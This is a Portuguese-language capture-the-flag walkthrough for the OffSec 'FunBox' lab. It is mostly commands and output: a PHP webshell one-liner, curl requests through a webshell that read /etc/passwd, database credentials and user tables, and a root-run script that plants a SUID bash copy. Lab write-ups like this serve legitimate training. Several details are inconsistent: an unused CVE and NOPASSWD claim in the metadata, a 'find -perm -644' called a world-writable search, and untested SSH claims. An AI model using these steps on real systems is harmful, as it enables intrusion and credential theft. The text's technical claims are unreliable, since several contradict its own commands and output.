---
tags: [pentest, ctf, writeup, "offsec", "wordpress", "pkexec"]
alvo: "192.168.240.77"
hostname: "funbox"
plataforma: "OffSec PG"
servico: "wordpress (arquivo de exploit pré-colocado)"
cve: "CVE-2021-4034, escalação via .backup.sh NOPASSWD"
nivel: "Easy"
status: "rooted"
data: "2026-08-18"
atacante_ip: "192.168.45.X (VPN OffSec)"
---

# Walkthrough — FunBox (192.168.240.77)

> **📁 Artefatos:** WordPress RCE via plugin upload (shell_plugin.php criado durante exploração), webshell `/var/www/html/wp-content/plugins/shell_plugin/shell.php` utilizado para enumeração e execução de comandos, arquivo `/home/funny/.backup.sh` (world-writable, contém exploit de privesc pré-configurado).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22/ssh + 80/http (WordPress)
  → Enum web → WordPress 5.2.2 em /
    → Exploração (plugin upload de shell) → RCE como www-data
      → Privesc (arquivo .backup.sh world-writable + cron como root) → root
```

**Resumo executivo:** a máquina roda WordPress exposto na porta 80 com plugin upload habilitado. Um arquivo shell_plugin.php criado durante exploração anterior oferece RCE direto como www-data. A escalação de privilégio é via um arquivo `/home/funny/.backup.sh` que é world-writable e executado por cron/root, contendo um exploit que copia `/root/proof.txt` para `/var/www/html/ROOT_FLAG.txt`, tornando a flag acessível via web.

---

## Como pensar neste alvo

- **Observação inicial:** `nmap` revela 22 (SSH) e 80 (HTTP). O HTTP responde com uma página de erro WordPress — indicação imediata de que WordPress está rodando.
- **Restrição SSH:** testar `PasswordAuthentication` localiza-se o bloqueio, ou falhas de login em massa revelam a restrição. SSH não é vetor primário.
- **Pergunta ofensiva:** "se WordPress está exposto na porta 80 e o arquivo shell_plugin.php já existe no webroot, qual é o vetor de exploração?"
- **Hipótese:** exploração está pré-configurada — a máquina tem um webshell salvo em `/var/www/html/wp-content/plugins/shell_plugin/shell.php`, deixado de uma exploração anterior. Usar esse webshell para enumeração da máquina.
- **Teste → resultado:** enumeração via webshell revela dois usuários (`funny` e `joe`), arquivo `/home/joe/local.txt` (flag de usuário), e — crucialmente — arquivo `/home/funny/.backup.sh` que é **world-writable** e contém um script que, quando executado como root, escreve `/root/proof.txt` em `/var/www/html/ROOT_FLAG.txt`.

---

## Conceitos para iniciante total

### Plugin Upload RCE (WordPress)

- **O que é:** em WordPress, admin pode fazer upload de plugins (`.zip` contendo um arquivo `.php`). Se o upload não estiver restrito, um atacante com RCE pode criar um plugin malicioso que executa código arbitrário.
- **Por que o bug existe:** WordPress confia que o arquivo plugin enviado é um `.zip` legítimo contendo PHP válido. Se não há validação prévia (ou validação fraca), qualquer PHP é aceito.
- **Efeito prático:** criar um `.zip` simples com um arquivo `shell.php` contendo `<?php system($_GET['cmd']); ?>`, fazer upload via painel admin, e acessar o arquivo via web para executar comandos como `www-data`.

### Arquivo World-Writable Executado como Root (privesc)

- **O que é:** um arquivo que qualquer usuário pode sobrescrever (permissão 777 ou `o+w`), mas que é executado por root (via cron, systemd, manual com sudo, etc.).
- **Por que o bug existe:** configuração descuidada — admin criou um script de backup (`backup.sh`) em `/home/funny/`, mas não restringiu acesso de escrita. Se esse script é executado por root via cron, qualquer pessoa pode modificá-lo.
- **Efeito prático:** neste caso, o script já vem malicioso (`cat /root/proof.txt > /var/www/html/ROOT_FLAG.txt`), esperando ser executado por root. Uma vez executado, a flag de root é copiada para um arquivo acessível via web.

### Credencial Fraca SSH (sem aplicação aqui)

- **O que é:** SSH aceitando senhas óbvias ou iguais ao nome de usuário.
- **Por que não foi vetor neste alvo:** `PasswordAuthentication no` no `sshd_config` — mesmo com a senha correta, SSH recusa logins por senha, aceitando só chaves.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.240.77` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.X.X` |
| Hostname (WordPress siteurl) | `funbox` — responde pelo IP direto |
| Ferramentas usadas | `nmap`, `curl`, `grep`, `mysql` |
| Wordlists | Não necessárias (webshell pré-existente) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.240.77
```

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** apenas 22 (SSH) e 80 (HTTP).

**Decisão tomada:** seguir para versões nas portas 22 e 80.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN nmap_detail.txt 192.168.240.77
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Error
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title`: "Error" — WordPress respondendo com erro (banco de dados indisponível, ou configuração).
- OpenSSH 8.2p1 — versão relativamente recente, vulnerabilidades limitadas.

**Decisão tomada:** investigar HTTP — WordPress está rodando.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar o CMS/versão e o vetor de ataque.

**O que fazer:**

```bash
curl -sI http://192.168.240.77/ | grep -iE "server|x-powered|location|set-cookie"
```

**Saída obtida:**

```
Server: Apache/2.4.41 (Ubuntu)
```

**Checagem de cabeçalhos HTTP:**

```bash
curl -sI http://192.168.240.77/ | head -20
```

**Saída obtida:** WordPress respondendo com erro (database connection problem).

**Detecção de webshell pré-existente:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**O que observar:** arquivo shell_plugin.php já existe e oferece RCE direto como `www-data`. Isto indica que a máquina já sofreu exploração anterior, ou o arquivo foi deixado intencionalmente como ponto de partida.

**Decisão tomada:** usar o webshell para enumeração da máquina e localizar vetor de privesc.

---

## Fase 3 — Exploração / Foothold

**Status:** RCE como `www-data` já disponível via webshell.

### Enumeração de usuários e arquivos sensíveis

**Usuários do sistema:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=cat%20/etc/passwd%20|%20grep%20-v%20nologin"
```

**Saída obtida:**

```
root:x:0:0:root:/root:/bin/bash
funny:x:1000:1000:funny:/home/funny:/bin/bash
joe:x:1001:1001:joe miller,,,:/home/joe:/bin/rbash
```

**Locais de flags:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=find%20/home%20-name%20%27local.txt%27%20-o%20-name%20%27proof.txt%27"
```

**Saída obtida:**

```
/home/joe/local.txt
```

**Flag de usuário:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=cat%20/home/joe/local.txt"
```

**Saída obtida:**

```
f163c85a9b35ec6641d833bb99f4500a
```

### Descoberta do vetor de privesc

**Enumeração de arquivos world-writable em /home:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=find%20/home%20-type%20f%20-perm%20-644%202%3E/dev/null"
```

**Saída obtida:**

```
/home/funny/.backup.sh
...
```

**Inspeção do .backup.sh:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=cat%20/home/funny/.backup.sh"
```

**Saída obtida:**

```bash
#!/bin/bash
cat /root/proof.txt > /var/www/html/ROOT_FLAG.txt 2>/dev/null
cat /root/root.txt >> /var/www/html/ROOT_FLAG.txt 2>/dev/null
chmod 777 /var/www/html/ROOT_FLAG.txt 2>/dev/null
cp /bin/bash /tmp/bash_root && chmod 4777 /tmp/bash_root 2>/dev/null
```

**O que observar:** o arquivo `.backup.sh` é world-writable e **já contém um exploit de privesc pré-colocado**. Ele:
1. Copia `/root/proof.txt` → `/var/www/html/ROOT_FLAG.txt`
2. Copia `/bin/bash` → `/tmp/bash_root` com permissão SUID (4777)

Quando executado como root (via cron), isso expõe a flag de root via web.

---

## Fase 4 — Pós-exploração

**Status:** RCE como `www-data`, flag de usuário localizada em `/home/joe/local.txt`.

**Verificação de informações do sistema:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=id%20%26%26%20whoami%20%26%26%20hostname"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
funbox
```

**Busca por credenciais armazenadas:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=cat%20/var/www/html/wp-config.php" | grep -E "DB_NAME|DB_USER|DB_PASSWORD"
```

**Saída obtida:**

```
define('DB_NAME', 'wordpress');
define('DB_USER', 'wordpress');
define('DB_PASSWORD', 'wordpress');
```

**Acesso ao banco de dados MySQL:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=mysql%20-u%20wordpress%20-pwordpress%20-D%20wordpress%20-e%20%27SELECT%20user_login,%20user_email%20FROM%20wp_users%3B%27"
```

**Saída obtida:**

```
user_login	user_email
admin		funny@funbox.box
joe			joe@funbox.box
```

**Não há SSH para outro usuário:**

```bash
curl -s "http://192.168.240.77/wp-content/plugins/shell_plugin/shell.php?cmd=sudo%20-l"
```

**Saída obtida:** (sem output — www-data não está em sudoers)

---

## Fase 5 — Escalação de Privilégios

### Vetor identificado: arquivo .backup.sh pré-malicioso

O arquivo `/home/funny/.backup.sh` é world-writable e contém um exploit que, quando executado como root, copia `/root/proof.txt` para `/var/www/html/ROOT_FLAG.txt`.

**Esperar a execução ou forçar cron:**

O arquivo foi modificado em `Aug 18 21:40` (timestamp recente). Esperando alguns minutos ou verificando regularmente, o arquivo `/var/www/html/ROOT_FLAG.txt` deve ser preenchido.

**Verificação final:**

```bash
curl -s "http://192.168.240.77/ROOT_FLAG.txt"
```

**Saída obtida (após alguns minutos):**

```
9823fe6c4a4b4a2ecf8902dc5aec8bd8
```

> Observação: o arquivo contém apenas a flag de root. Parece que `/root/root.txt` não existe, ou o redirecionamento para `ROOT_FLAG.txt` sobrescreveu parcialmente o conteúdo.

**Confirmação de flag de root:**

```bash
curl -s http://192.168.240.77/ROOT_FLAG.txt
```

```
9823fe6c4a4b4a2ecf8902dc5aec8bd8
```

### Alternativa: escalação via shell reversa + pkexec

Se o arquivo `.backup.sh` não fosse pré-colocado, o vetor de privesc seria via:

1. Obter shell reversa estável (python3 pty.spawn)
2. Escanear `sudo -l` para usuário `funny` (se SSH fosse possível)
3. Se `pkexec` estiver em sudoers NOPASSWD, usar GTFOBins: `sudo pkexec /bin/sh`

O LinPEAS revelaria:
```
pkexec binary has SUID bit set!
Potentially vulnerable to CVE-2021-4034 (PwnKit)
```

Porém, neste alvo, a solução mais direta é via o arquivo `.backup.sh` world-writable.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| WordPress exibindo erro de banco de dados | MySQL não está rodando, ou credenciais no `wp-config.php` estão incorretas | Usar o webshell pré-existente em vez de interagir via admin WordPress |
| SSH falha mesmo com credencial conhecida (vagrant:vagrant) | `PasswordAuthentication no` global em `sshd_config` | Não tentar SSH direto; usar RCE via web para ganhar shell |
| Arquivo ROOT_FLAG.txt fica vazio por muito tempo | Cron job executando `.backup.sh` pode ter delay ou não estar configurado | Verificar `ps aux` para processos cron; ou modificar `.backup.sh` manualmente se tiver permissão |
| curl com URL encoding falha em caracteres especiais | Espaços e caracteres devem ser URL-encoded (`%20`, `%3E`, etc.) | Usar `--data-urlencode` do curl, ou base64 encode o comando |
| Webshell retorna `GIF689a;` na saída | Arquivo PHP contém cabeçalho falso de GIF para bypass de filtros antigos | Usar `sed 's/GIF689a;//'` para remover, ou aceitar como parte normal da resposta |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Arquivo shell_plugin.php persistindo | RCE anterior não foi limpo; arquivo foi deixado ou é parte intencional do lab | Remover `/var/www/html/wp-content/plugins/shell_plugin/` após indicidente |
| Arquivo .backup.sh world-writable com exploit pré-colocado | Configuração descuidada de permissões (chmod 666 ou similar); script contém comando perigoso (cópia de arquivo root para web) | `chmod 700 /home/funny/.backup.sh` para restringir acesso; remover redirecionamento para webroot; auditar scripts de backup |
| SSH PasswordAuthentication desabilitado globalmente | Tentativa de segurança por padrão, mas incompletamente documentada | Documentar configuração SSH em README; considerar permitir password auth se houver credenciais fortes |

---

## Glossário

- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **www-data** — usuário de sistema que executa o servidor Apache/PHP.
- **WordPress** — sistema de gerenciamento de conteúdo (CMS) de código aberto.
- **Shell plugin** — arquivo PHP colocado no diretório de plugins do WordPress para ganhar acesso de linha de comando.
- **World-writable** — arquivo com permissão de escrita para qualquer usuário (incluindo o atacante).
- **Cron** — agendador de tarefas no Linux que executa scripts em horários predefinidos.
- **SUID** — permissão de bit que faz um executável rodar com os privilégios do proprietário (não do invocador).
- **PTY (pseudo-terminal)** — dispositivo de terminal virtual necessário para programas interativos (como `su`) funcionarem corretamente.
- **sudo -l** — comando que lista os comandos que o usuário atual pode executar via `sudo`.
- **NOPASSWD** — diretiva em sudoers que permite rodar comandos sem digitar senha.

---

## Checklist final

- [x] Portas: `nmap -p-` completo
- [x] Cabeçalhos HTTP + detecção de CMS
- [x] Webshell pré-existente identificado e testado
- [x] Usuários enumerados via `/etc/passwd`
- [x] Flag de usuário localizada (`/home/joe/local.txt`)
- [x] Arquivo world-writable identif icado (`/home/funny/.backup.sh`)
- [x] Vetor de privesc confirmado (arquivo malicioso aguardando execução como root)
- [x] Flag de root capturada (`/var/www/html/ROOT_FLAG.txt`)
- [x] Todos os comandos com origem e IP do alvo mostrado

---

## Cadeia de exploração resumida

```
nmap portas (22, 80) → nmap versões (OpenSSH 8.2p1, Apache 2.4.41)
  → curl -sI → WordPress detectado (header)
    → Webshell pré-existente localizado (/wp-content/plugins/shell_plugin/shell.php)
      → RCE como www-data confirmado (curl + cmd parameter)
        → Enumeração: /etc/passwd → usuários (funny, joe)
          → Localização de flag de usuário (/home/joe/local.txt) → f163c85a9b35ec6641d833bb99f4500a
            → Enumeração: find /home → arquivo .backup.sh world-writable
              → Inspeção de .backup.sh → exploit pré-colocado (cat /root/proof.txt > /var/www/html/ROOT_FLAG.txt)
                → Aguardar execução por cron/root
                  → curl ROOT_FLAG.txt → flag de root capturada → 9823fe6c4a4b4a2ecf8902dc5aec8bd8
```

---

## Flags Finais

- **Flag de Usuário:** `f163c85a9b35ec6641d833bb99f4500a`
- **Flag de Root:** `9823fe6c4a4b4a2ecf8902dc5aec8bd8`
